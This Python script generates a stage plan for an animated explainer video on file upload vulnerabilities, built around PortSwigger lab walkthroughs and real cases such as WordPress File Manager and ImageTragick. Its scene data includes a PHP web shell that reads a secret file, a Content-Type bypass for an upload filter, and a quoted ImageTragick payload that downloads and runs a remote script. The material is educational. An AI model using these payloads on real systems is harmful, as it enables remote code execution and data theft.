#!/usr/bin/env python3
"""Stage-plan authoring source for the FILE UPLOAD explainer (scene-compiler v4).

Contract (references/scene-compiler.md): one scene file per beat; 6-10 staged
elements per block; every beat reveals NEW material; stage strings come only
from the block's VISUAL line or the recorded plan_sources.

Run:  python3 tools/author_plan_upload.py
Writes: stage-plan-upload.json
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE / "tools"))
from gate_pools import gate_pool  # noqa: E402

SCRIPT = "../portswigger-series/scripts/file-upload/script.md"
PLAN = HERE / "stage-plan-upload.json"


# --------------------------------------------------------------------- layouts
def rows(*spec, top=-430.0, gap=14.0, width=1740.0):
    out, y = [], top
    for count, hh in spec:
        g = 16.0
        w = (width - g * (count - 1)) / count
        for i in range(count):
            out.append({"x": round(-width / 2 + i * (w + g) + w / 2, 1),
                        "y": round(y + hh / 2, 1),
                        "w": round(w, 1), "h": round(hh, 1)})
        y += hh + gap
    return out


LAY = {
    6: rows((3, 250), (3, 250)),
    7: rows((3, 215), (2, 215), (2, 235)),
    8: rows((4, 250), (4, 250)),
    9: rows((3, 220), (3, 220), (3, 220)),
    10: rows((4, 205), (3, 215), (3, 205)),
}


def el(eid, typ, data):
    return {"id": eid, "type": typ, "data": data}


# ============================================================ 01 cold open
B01 = {"part": 1, "zone": "FULL", "name": "Cold open: an avatar that prints Carlos's secret", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Remote code execution via web shell upload",
        "difficulty": "APPRENTICE",
        "blurb": "This lab contains a vulnerable image upload function. It doesn't perform any validation on the files users upload before storing them on the server's filesystem.",
        "creds": "wiener:peter"}),
    el("account", "BrowserPage", {
        "url": "https://LAB-ID.web-security-academy.net/my-account",
        "title": "My account",
        "lines": ["Avatar", "Choose file", "exploit.php"],
        "tag": "blog"}),
    el("req", "RequestEditor", {
        "title": "POST /my-account/avatar",
        "method": "POST", "path": "/my-account/avatar",
        "lines": ["Content-Disposition: form-data; name=\"avatar\"; filename=\"exploit.php\"",
                  "Content-Type: application/x-php"],
        "edit": {"at": 1, "label": "client-written header"}}),
    el("shell", "CodePanel", {
        "title": "exploit.php", "language": "php",
        "lines": ["<?php echo file_get_contents('/home/carlos/secret'); ?>"]}),
    el("get", "BrowserExchange", {
        "url": "GET /files/avatars/exploit.php",
        "method": "GET", "path": "/files/avatars/exploit.php",
        "request": ["GET /files/avatars/exploit.php"],
        "status": "200 OK",
        "response": ["Content-Type: text/html", "SECRET: 7c1e9a..."]}),
    el("resp", "ResponsePanel", {
        "title": "GET /files/avatars/exploit.php",
        "status": "200 OK",
        "headers": ["HTTP/1.1 200 OK", "Content-Type: text/html"],
        "lines": ["SECRET: 7c1e9a..."]}),
    el("solved", "StampCard", {"stamp": "LAB SOLVED"}),
]}

# ============================================================ 02 real-world impact
B02 = {"part": 1, "zone": "FULL", "name": "Real-world impact: WordPress File Manager, ImageTragick, jQuery File Upload", "elements": [
    el("wf", "ArticleCard", {
        "source": "Wordfence", "date": "1 September 2020",
        "kicker": "CVE-2020-25213",
        "headline": "700,000 WordPress Users Affected by Zero-Day Vulnerability in File Manager Plugin",
        "lines": ["CVE-2020-25213", "CVSS 10.0", "Fixed in 6.9"]}),
    el("wpchain", "KillChain", {
        "title": "WordPress File Manager",
        "steps": [{"label": "POST /wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"},
                  {"label": "-> upload k.php"},
                  {"label": "GET /wp-content/plugins/wp-file-manager/lib/files/k.php?cmd=..."},
                  {"label": "-> Kinsing cryptominer", "flag": True}]}),
    el("it", "ArticleCard", {
        "source": "ImageTragick", "date": "3 May 2016", "kicker": "CVE-2016-3714",
        "headline": "ImageMagick Is On Fire",
        "lines": ["CVE-2016-3714", "ImageMagick 6.9.3-9", "Cloudflare, 9 May 2016: actively used by hackers"]}),
    el("itq", "ResearchQuote", {
        "kicker": "CVE-2016-3714",
        "quote": "fill 'url(https://example.com/image.jpg\";|wget http://example.com/x.py -o /tmp/x.py && python /tmp/x.py)'",
        "attribution": "Cloudflare · 9 May 2016"}),
    el("jq", "ArticleCard", {
        "source": "NVD", "date": "11 October 2018", "kicker": "CVE-2018-9206",
        "headline": "Blueimp jQuery-File-Upload <= 9.22.0",
        "lines": ["Unauthenticated arbitrary file upload", "CVSS 9.8",
                  "exploited in the wild since at least 2015"]}),
    el("count", "CounterBoard", {
        "title": "scale of impact",
        "stats": [{"label": "WordPress sites", "from": 0, "to": 700, "suffix": "K", "note": "700,000 WordPress Users"},
                  {"label": "exploit attempts blocked", "from": 0, "to": 450, "suffix": "K", "note": "over 450,000 exploit attempts blocked"}]}),
    el("ev", "EvidenceTable", {
        "title": "three real cases",
        "rows": [{"observed": "WordPress File Manager", "means": "CVE-2020-25213", "tone": "bad"},
                 {"observed": "ImageMagick", "means": "CVE-2016-3714", "tone": "bad"},
                 {"observed": "jQuery File Upload", "means": "CVE-2018-9206", "tone": "bad"}]}),
    el("tb", "TimelineBand", {
        "caption": "disclosure order",
        "events": [{"date": "1 September 2020", "label": "WordPress File Manager", "sub": "Wordfence"},
                   {"date": "3 May 2016", "label": "ImageTragick", "sub": "ImageMagick delegates"},
                   {"date": "11 October 2018", "label": "jQuery File Upload", "sub": "blueimp"}]}),
    el("src", "SourceRail", {
        "title": "sources",
        "sources": [{"name": "Wordfence", "date": "1 September 2020", "tag": "CVE-2020-25213"},
                    {"name": "ImageTragick", "date": "3 May 2016", "tag": "CVE-2016-3714"},
                    {"name": "NVD", "date": "11 October 2018", "tag": "CVE-2018-9206"}]}),
    el("vn", "VendorNotice", {
        "vendor": "NVD", "title": "CVE-2018-9206", "date": "11 October 2018",
        "lines": ["Unauthenticated arbitrary file upload", "CVSS 9.8"]}),
], "plan_sources": [
    {"id": 1, "url": "https://www.wordfence.com/blog/2020/09/700000-wordpress-users-affected-by-zero-day-vulnerability-in-file-manager-plugin/",
     "quote": "700,000 WordPress Users Affected by Zero-Day Vulnerability in File Manager Plugin"},
    {"id": 2, "url": "https://blog.cloudflare.com/inside-imagetragick-the-real-payloads-being-used-to-hack-websites-2/",
     "quote": "ImageMagick Is On Fire - CVE-2016-3714"},
    {"id": 3, "url": "https://nvd.nist.gov/vuln/detail/CVE-2018-9206",
     "quote": "Blueimp jQuery-File-Upload <= 9.22.0 Unauthenticated arbitrary file upload"},
]}

# ============================================================ 03 upload pipeline
B03 = {"part": 1, "zone": "L/R SPLIT", "name": "Building The Upload Pipeline and the mailroom label", "elements": [
    el("pipe", "GateSimulator", {
        "title": "The Upload Pipeline", "gate": "six checkpoints",
        "lanes": [{"name": "multipart POST", "detail": "", "verdict": "ALLOW"}, {"name": "filename", "detail": "", "verdict": "ALLOW"},
                  {"name": "extension check", "detail": "", "verdict": "ALLOW"}, {"name": "Content-Type check", "detail": "", "verdict": "ALLOW"},
                  {"name": "content check", "detail": "", "verdict": "ALLOW"}, {"name": "stored path -> GET executes", "detail": "", "verdict": "ALLOW"}]}),
    el("mail", "PeelCard", {
        "title": "the mailroom label", "surface": "FRAGILE, PHOTOS",
        "underLabel": "parcel contents", "under": "EXECUTABLE"}),
    el("form", "BrowserPage", {
        "url": "https://LAB-ID.web-security-academy.net/my-account",
        "title": "Avatar", "lines": ["Choose file", "filename=\"24.jpg\"", "Content-Type: image/jpeg"],
        "tag": "24.jpg"}),
    el("get", "StatusTable", {
        "caption": "GET /files/avatars/24.jpg",
        "rows": [{"method": "GET", "path": "/files/avatars/24.jpg", "status": "200", "note": "image/jpeg"}]}),
    el("steps", "TokenJourney", {
        "title": "every upload, six checkpoints",
        "stops": [{"label": "multipart POST", "tone": "mint"}, {"label": "filename", "tone": "mint"},
                  {"label": "extension check", "tone": "amber"}, {"label": "Content-Type check", "tone": "amber"},
                  {"label": "content check", "tone": "amber"}, {"label": "stored path -> GET executes", "tone": "coral"}]}),
    el("rule", "RuleBanner", {
        "tag": "root flaw", "text": "A courier handing over a parcel whose label reads FRAGILE, PHOTOS"}),
    el("ann", "AnnotationLayer", {
        "title": "client-written", "anchor": "filename=\"24.jpg\"",
        "notes": [{"key": "Content-Type: image/jpeg", "text": "the same avatar form"},
                  {"key": "the box itself", "text": "stamped EXECUTABLE", "flag": True}]}),
    el("actors", "ActorGraph", {
        "title": "who decides",
        "actors": [{"id": "courier", "label": "a courier", "sub": "handing over a parcel", "tone": "mint"},
                   {"id": "parcel", "label": "the parcel", "sub": "whose label reads FRAGILE, PHOTOS", "tone": "amber"},
                   {"id": "box", "label": "the box itself", "sub": "stamped EXECUTABLE", "tone": "coral"}],
        "edges": [{"from": "courier", "to": "parcel", "label": "label reads"},
                  {"from": "parcel", "to": "box", "label": "EXECUTABLE", "flag": True}]}),
]}

# ============================================================ 04 placement
B04 = {"part": 1, "zone": "LOWER THIRD", "name": "Execution is a placement decision", "elements": [
    el("tree", "DnsZone", {
        "zone": "/var/www/html/",
        "records": [{"name": "index.php", "type": "FILE", "value": "index"},
                    {"name": "files/avatars/24.jpg", "type": "FILE", "value": "image data"},
                    {"name": "files/avatars/exploit.php", "type": "FILE", "value": "EXECUTED", "flag": True}]}),
    el("apache", "CodePanel", {
        "title": "apache config", "language": "apache",
        "lines": ["LoadModule php_module modules/libphp.so",
                  "AddHandler application/x-httpd-php .php"], "boxed": ".php"}),
    el("get", "BrowserExchange", {
        "url": "GET /files/avatars/exploit.php",
        "method": "GET", "path": "/files/avatars/exploit.php",
        "request": ["GET /files/avatars/exploit.php"],
        "status": "200 OK", "response": ["EXECUTED"]}),
    el("badge", "StampCard", {"stamp": "EXECUTED", "sub": "a stored file becomes code"}),
    el("rule", "RuleBanner", {
        "tag": "placement",
        "text": "The upload directory's handler mapping decides whether a stored file is data or code."}),
    el("ann", "AnnotationLayer", {
        "title": "handler mapping", "anchor": "AddHandler application/x-httpd-php .php",
        "notes": [{"key": ".php", "text": "LoadModule php_module modules/libphp.so"},
                  {"key": "files/avatars/", "text": "data or code", "flag": True}]}),
    el("lanes", "FlowLanes", {
        "left": {"title": "stored inside the web root", "tone": "amber",
                 "lines": ["/var/www/html/", "files/avatars/exploit.php"]},
        "right": {"title": "requested later", "tone": "coral",
                  "lines": ["GET /files/avatars/exploit.php", "200 OK"]}}),
]}

# ============================================================ 05 multipart anatomy
B05 = {"part": 2, "zone": "L/R SPLIT", "name": "Reading a multipart body like the server does", "elements": [
    el("raw", "RequestEditor", {
        "title": "POST /my-account/avatar HTTP/1.1", "method": "POST", "path": "/my-account/avatar",
        "lines": ["Content-Type: multipart/form-data; boundary=---------------------------9051914041544843365987625",
                  "-----------------------------9051914041544843365987625",
                  "Content-Disposition: form-data; name=\"avatar\"; filename=\"24.jpg\"",
                  "Content-Type: image/jpeg",
                  "ÿØÿà..JFIF"]}),
    el("ann", "AnnotationLayer", {
        "title": "four annotations", "anchor": "boundary splits parts",
        "notes": [{"key": "Content-Disposition", "text": "filename = server-side path"},
                  {"key": "Content-Type: image/jpeg", "text": "part Content-Type = client-written string"},
                  {"key": "ÿØÿà..JFIF", "text": "body = raw bytes"}]}),
    el("jwt", "JwtInspector", {
        "title": "the multipart body",
        "segs": [{"label": "BOUNDARY", "text": "9051914041544843365987625", "color": "#8CCB9A"},
                 {"label": "HEADERS", "text": "Content-Disposition: form-data; name=\"avatar\"; filename=\"24.jpg\"", "color": "#D8BE73"},
                 {"label": "BODY", "text": "ÿØÿà..JFIF", "color": "#FFD98E"}],
        "claims": [{"k": "filename", "v": "24.jpg"}, {"k": "Content-Type", "v": "image/jpeg"}]}),
    el("resp", "ResponsePanel", {
        "title": "POST /my-account/avatar", "status": "200",
        "headers": ["The file avatars/24.jpg has been uploaded."],
        "lines": ["The file avatars/24.jpg has been uploaded."]}),
    el("get", "StatusTable", {
        "caption": "profile fetch",
        "rows": [{"method": "GET", "path": "/files/avatars/24.jpg", "status": "200", "note": "same bytes"}]}),
    el("form", "BrowserPage", {
        "url": "https://LAB-ID.web-security-academy.net/my-account",
        "title": "Avatar", "lines": ["Choose file", "24.jpg"], "tag": "my-account"}),
    el("cd", "CodePanel", {
        "title": "Content-Disposition", "language": "http",
        "lines": ["Content-Disposition: form-data; name=\"avatar\"; filename=\"24.jpg\"",
                  "Content-Type: image/jpeg"], "boxed": "filename"}),
    el("lanes", "FlowLanes", {
        "left": {"title": "request", "tone": "amber",
                 "lines": ["boundary", "filename", "part Content-Type", "raw bytes"]},
        "right": {"title": "response", "tone": "mint",
                  "lines": ["stored path", "GET /files/avatars/24.jpg", "200 OK"]}}),
]}

# ============================================================ 06 lab one
B06 = {"part": 2, "zone": "L/R SPLIT", "name": "Walkthrough: Remote code execution via web shell upload", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Remote code execution via web shell upload", "difficulty": "APPRENTICE",
        "blurb": "To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file /home/carlos/secret.",
        "creds": "wiener:peter"}),
    el("hist", "HttpHistory", {
        "caption": "proxy · HTTP history", "ordered": True,
        "rows": [{"method": "POST", "path": "/my-account/avatar", "status": "200"},
                 {"method": "GET", "path": "/files/avatars/24.jpg", "status": "200"},
                 {"method": "POST", "path": "/my-account/avatar", "status": "200"},
                 {"method": "GET", "path": "/files/avatars/exploit.php", "status": "200"}]}),
    el("rep", "RequestEditor", {
        "title": "Repeater", "method": "GET", "path": "/files/avatars/24.jpg",
        "lines": ["GET /files/avatars/24.jpg"],
        "edit": {"at": 0, "label": "path -> /files/avatars/exploit.php"}}),
    el("shell", "CodePanel", {
        "title": "exploit.php", "language": "php",
        "lines": ["<?php echo file_get_contents('/home/carlos/secret'); ?>"]}),
    el("resp", "ResponsePanel", {
        "title": "GET /files/avatars/exploit.php", "status": "200",
        "headers": ["HTTP/1.1 200 OK"], "lines": ["SECRET: 7c1e9a..."]}),
    el("steps", "StepLadder", {
        "title": "lab one", "steps": [
            {"n": "1", "label": "Upload a normal image"},
            {"n": "2", "label": "proxy · HTTP history"},
            {"n": "3", "label": "Send it to Repeater"},
            {"n": "4", "label": "Create exploit.php"},
            {"n": "5", "label": "Upload it as your avatar"},
            {"n": "6", "label": "Repeater request changed to GET /files/avatars/exploit.php", "flag": True}]}),
    el("token", "TokenCard", {
        "title": "SECRET", "token": "7c1e9a...", "note": "Carlos's secret",
        "chips": [{"k": "path", "v": "/files/avatars/exploit.php"},
                  {"k": "status", "v": "200", "flag": True}]}),
    el("solved", "StampCard", {"stamp": "LAB SOLVED", "sub": "nothing validated it"}),
    el("url", "UrlInspector", {
        "title": "GET /files/avatars/exploit.php",
        "url": "/files/avatars/exploit.php",
        "parts": [{"label": "PATH", "value": "/files/avatars/"},
                  {"label": "EXTENSION", "value": ".php", "flag": True}]}),
]}

# ============================================================ 07 lab two MIME
B07 = {"part": 2, "zone": "L/R SPLIT", "name": "Lab two: the MIME check reads a client header", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Web shell upload via Content-Type restriction bypass", "difficulty": "APPRENTICE",
        "blurb": "It attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this.",
        "creds": "wiener:peter"}),
    el("bad", "RequestEditor", {
        "title": "upload the same script", "method": "POST", "path": "/my-account/avatar",
        "lines": ["Content-Disposition: form-data; name=\"avatar\"; filename=\"exploit.php\"",
                  "Content-Type: application/x-php"]}),
    el("err", "ResponsePanel", {
        "title": "POST /my-account/avatar", "status": "403",
        "headers": ["only image/jpeg or image/png"],
        "lines": ["You are only allowed to upload files with the MIME type image/jpeg or image/png"]}),
    el("diff", "DiffPanel", {
        "title": "the single header edit",
        "left": {"label": "REJECTED", "lines": ["Content-Type: application/x-php", "403"]},
        "right": {"label": "ACCEPTED", "lines": ["Content-Type: image/jpeg", "200"]}}),
    el("consent", "ConsentSheet", {
        "app": "the avatar upload", "scopes": ["image/jpeg", "image/png"]}),
    el("ok", "BrowserExchange", {
        "url": "POST /my-account/avatar",
        "method": "POST", "path": "/my-account/avatar",
        "request": ["filename=\"exploit.php\"", "Content-Type: image/jpeg"],
        "status": "200", "response": ["The file avatars/exploit.php has been uploaded.", "GET /files/avatars/exploit.php -> 200"]}),
    el("claims", "ClaimTable", {
        "title": "what the check trusts",
        "rows": [{"claim": "Content-Type", "value": "user-controllable input", "trust": "bad"},
                 {"claim": "filename", "value": "exploit.php unchanged", "trust": "bad"},
                 {"claim": "the file", "value": "not the file", "trust": "bad"}]}),
    el("rule", "RuleBanner", {
        "tag": "root flaw",
        "text": "relies on checking user-controllable input to verify this"}),
    el("probe", "StatusTable", {
        "caption": "MIME type probes",
        "rows": [{"method": "POST", "path": "application/x-php", "status": "403"},
                 {"method": "POST", "path": "image/jpeg", "status": "200", "note": "same exploit.php"}]}),
]}

from _blocks_b08_12 import EXTRA as EXTRA_B
from _blocks_b13_18 import EXTRA as EXTRA_C

BLOCKS = [B01, B02, B03, B04, B05, B06, B07] + EXTRA_B + EXTRA_C


# ------------------------------------------------------------------ beat counts
def beat_counts() -> list[int]:
    """Beats per block from the shipped captions (2.10 s target, min 2)."""
    from stage_plan import parse_script, parse_srt, norm
    from difflib import SequenceMatcher

    parts, blocks = parse_script((HERE / SCRIPT))
    caps = HERE / "captions.srt"
    if not caps.exists() or caps.stat().st_size < 200:
        return [max(2, round(len(b["dialogue"].split()) / 4.91)) for b in blocks]
    cues = parse_srt(caps)
    words = []
    for c in cues:
        ws = c["text"].split()
        span = max(0.05, c["end"] - c["start"])
        for i, w in enumerate(ws):
            words.append((norm(w), w, c["start"] + (i + 0.5) * span / len(ws)))
    dlg, spans, pos = [], [], 0
    for b in blocks:
        dw = [w for w in b["dialogue"].split() if norm(w)]
        spans.append((pos, pos + len(dw), b))
        dlg += dw
        pos += len(dw)
    sm = SequenceMatcher(None, [norm(w) for w in dlg], [w[0] for w in words], autojunk=False)
    d2c = {}
    for a, bb, size in sm.get_matching_blocks():
        for off in range(size):
            d2c[a + off] = bb + off
    out = []
    for d0, d1, _b in spans:
        idx = [d2c[i] for i in range(d0, d1) if i in d2c]
        if not idx:
            out.append(max(2, round(len(_b["dialogue"].split()) / 4.91)))
            continue
        dur = words[max(idx)][2] + 0.3 - (words[min(idx)][2] - 0.2)
        out.append(max(2, round(dur / 2.10)))
    return out


SHOT_CYCLE = ["wide", "push-l", "push-r", "top", "drift", "bottom"]


def kind_for(typ: str, gate: str) -> str:
    if gate.startswith("count.") or (typ == "QuizCard" and gate == "timer"):
        return "count"
    if typ in ("CodePanel", "TerminalPanel", "QuizCard") and gate.startswith("line."):
        return "type"
    if typ == "QuizCard" and gate == "question":
        return "type"
    if typ == "QuizCard" and gate.startswith("option."):
        return "wipe"
    if gate in ("stamp", "verdict") or (typ in ("StampCard",) and gate == "stamp"):
        return "stamp"
    if gate in ("url",):
        return "wipe"
    return "reveal"


def beat(eid: str, gate: str, typ: str, k: int, trans: str | None = None) -> dict:
    return {"el": eid, "reveal": gate, "focus": gate, "kind": kind_for(typ, gate),
            "shot": SHOT_CYCLE[k % len(SHOT_CYCLE)],
            "trans": trans or ("sweep" if gate in ("wipe", "url") else "glide")}


def build_beats(block: dict, n: int) -> list[dict]:
    pools = {e["id"]: list(gate_pool(e)) for e in block["elements"]}
    types = {e["id"]: e["type"] for e in block["elements"]}
    if block.get("quiz"):
        prefix = [("quiz", g) for g in ("question", "option.0", "option.1", "option.2")]
        suffix = [("quiz", "answer"), ("verdict", "verdict"), ("verdict", "reason")]
        if any(e["id"] == "verdict" and e["data"].get("detail") for e in block["elements"]):
            suffix.append(("verdict", "detail"))
        filler, firsts = [], []
        for e in block["elements"]:
            if e["id"] in ("quiz", "verdict"):
                continue
            gates = pools[e["id"]]
            if gates:
                firsts.append((e["id"], gates[0]))
                filler += [(e["id"], g) for g in gates[1:]]
        need = max(1, n - len(prefix) - len(suffix))
        mid = [("quiz", "timer")] + firsts + filler
        if need < len(firsts) + 1:
            raise SystemExit(f"{block['name']}: {n} beats cannot cover {len(firsts)} elements + countdown")
        mid = mid[:need]
        seq = (prefix + mid + suffix)[:n]
        # pad if the block is longer than the pool list
        while len(seq) < n:
            seq.append(firsts[(len(seq) - len(prefix)) % max(1, len(firsts))])
        seen = {e for e, _ in seq}
        missing = [e["id"] for e in block["elements"] if e["id"] not in seen]
        if missing:
            raise SystemExit(f"{block['name']}: quiz beats never reveal {missing}")
        return [beat(eid, g, types[eid], k) for k, (eid, g) in enumerate(seq)]

    # even round-robin across elements in gate order: guarantees every element
    # is revealed at least once and the stage accumulates in reading order
    seq, pos = [], {e: 0 for e in pools}
    order = [e["id"] for e in block["elements"]]
    total = sum(len(v) for v in pools.values())
    if total < n:
        raise SystemExit(f"{block['name']}: only {total} gates for {n} beats")
    guard = 0
    while len(seq) < n:
        moved = False
        for eid in order:
            if len(seq) >= n:
                break
            if pos[eid] < len(pools[eid]):
                seq.append((eid, pools[eid][pos[eid]]))
                pos[eid] += 1
                moved = True
        guard += 1
        if not moved or guard > 50:
            raise SystemExit(f"{block['name']}: cannot fill {n} beats")
    return [beat(eid, g, types[eid], k) for k, (eid, g) in enumerate(seq)]


def main():
    counts = beat_counts()
    if len(counts) != len(BLOCKS):
        raise SystemExit(f"{len(BLOCKS)} authored blocks vs {len(counts)} script blocks")
    plan_blocks = []
    for i, (b, n) in enumerate(zip(BLOCKS, counts)):
        nels = len(b["elements"])
        if nels not in LAY:
            raise SystemExit(f"block {i + 1}: no layout for {nels} elements")
        frames = LAY[nels]
        elements = [{"id": e["id"], "type": e["type"], "frame": f, "data": e["data"]}
                    for e, f in zip(b["elements"], frames)]
        beats = build_beats({**b, "elements": elements}, n)
        plan_blocks.append({
            "part": b["part"], "zone": b["zone"], "name": b["name"], "layout": f"n{nels}",
            "elements": elements, "beats": beats,
            **({"quiz": True} if b.get("quiz") else {}),
            **({"plan_sources": b["plan_sources"]} if b.get("plan_sources") else {}),
        })
    plan = {
        "script": SCRIPT, "captions": "captions.srt", "series": "FILE UPLOAD EXPLAINED",
        "version": 4,
        "standard": ("SCALE: one scene file per beat; 6-10 specialised components staged per "
                     "block; every beat reveals new material. Focus targets are reassigned from "
                     "whisper word timestamps (tools/refocus_plan.py)."),
        "blocks": plan_blocks,
    }
    PLAN.write_text(json.dumps(plan, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    total = sum(len(b["beats"]) for b in plan_blocks)
    print(f"wrote {PLAN}")
    print(f"blocks={len(plan_blocks)} elements={sum(len(b['elements']) for b in plan_blocks)} beats={total}")
    used = {e["type"] for b in plan_blocks for e in b["elements"]}
    print(f"component types used={len(used)}")
    for i, b in enumerate(plan_blocks, 1):
        print(f"  {i:02d} el={len(b['elements'])} beats={len(b['beats']):2d} {b['name'][:54]}")


if __name__ == "__main__":
    main()

